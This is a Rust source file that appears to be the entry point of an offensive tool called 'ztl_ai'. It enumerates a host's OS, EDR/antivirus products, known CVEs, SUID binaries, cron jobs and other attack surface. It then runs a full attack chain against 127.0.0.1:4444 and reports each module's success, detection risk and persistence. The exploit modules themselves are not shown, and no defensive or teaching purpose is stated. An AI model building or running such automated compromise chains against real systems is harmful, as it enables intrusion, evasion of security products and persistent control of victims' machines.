//! Full system enumeration and attack chain execution

use ztl_ai::brain::enumerator::SystemEnumerator;
use ztl_ai::brain::attacker::AttackExecutor;

fn main() {
    println!("[+] Starting full system enumeration...");
    let enumerator = SystemEnumerator::new();
    let profile = enumerator.enumerate();
    
    println!("[+] OS: {} {}", profile.os.name, profile.os.version);
    println!("[+] Kernel: {}", profile.kernel.release);
    println!("[+] CPU: {} ({} cores)", profile.hardware.cpu_model, profile.hardware.cpu_cores);
    println!("[+] Memory: {} MB total", profile.hardware.memory_total / 1024 / 1024);
    println!("[+] EDR/AV detected: {} products", profile.edr_av.detected.len());
    for edr in &profile.edr_av.detected {
        println!("    - {} (confidence: {})", edr.name, edr.confidence);
    }
    println!("[+] Kernel driver: {}", profile.edr_av.kernel_driver);
    println!("[+] Services: {}", profile.services.len());
    println!("[+] Processes: {}", profile.processes.len());
    println!("[+] Listening ports: {}", profile.network.listening_ports.len());
    println!("[+] Vulnerabilities: {}", profile.vulnerabilities.len());
    for v in &profile.vulnerabilities {
        println!("    - {} ({}) CVSS: {} {}", v.cve_id, v.severity, v.cvss, v.exploit_maturity);
    }
    println!("[+] Attack surface:");
    println!("    SUID binaries: {}", profile.attack_surface.suid_binaries.len());
    println!("    Capabilities: {}", profile.attack_surface.capabilities_binaries.len());
    println!("    World writable dirs: {}", profile.attack_surface.world_writable_dirs.len());
    println!("    Cron jobs: {}", profile.attack_surface.cron_jobs.len());
    println!("    Container runtimes: {:?}", profile.attack_surface.container_runtimes);
    println!("    Exposed services: {:?}", profile.attack_surface.exposed_services);
    
    println!("\n[+] Executing attack chain...");
    let mut attacker = AttackExecutor::new(profile);
    let results = attacker.execute_full_chain("127.0.0.1", 4444);
    
    for r in results {
        println!("[+] Module: {} | Success: {} | Risk: {:.0}% | Persistence: {}", 
            r.module, r.success, r.detection_risk * 100.0, r.persistence);
        println!("    Output: {}", r.output);
        if !r.artifacts.is_empty() {
            println!("    Artifacts: {:?}", r.artifacts);
        }
    }
}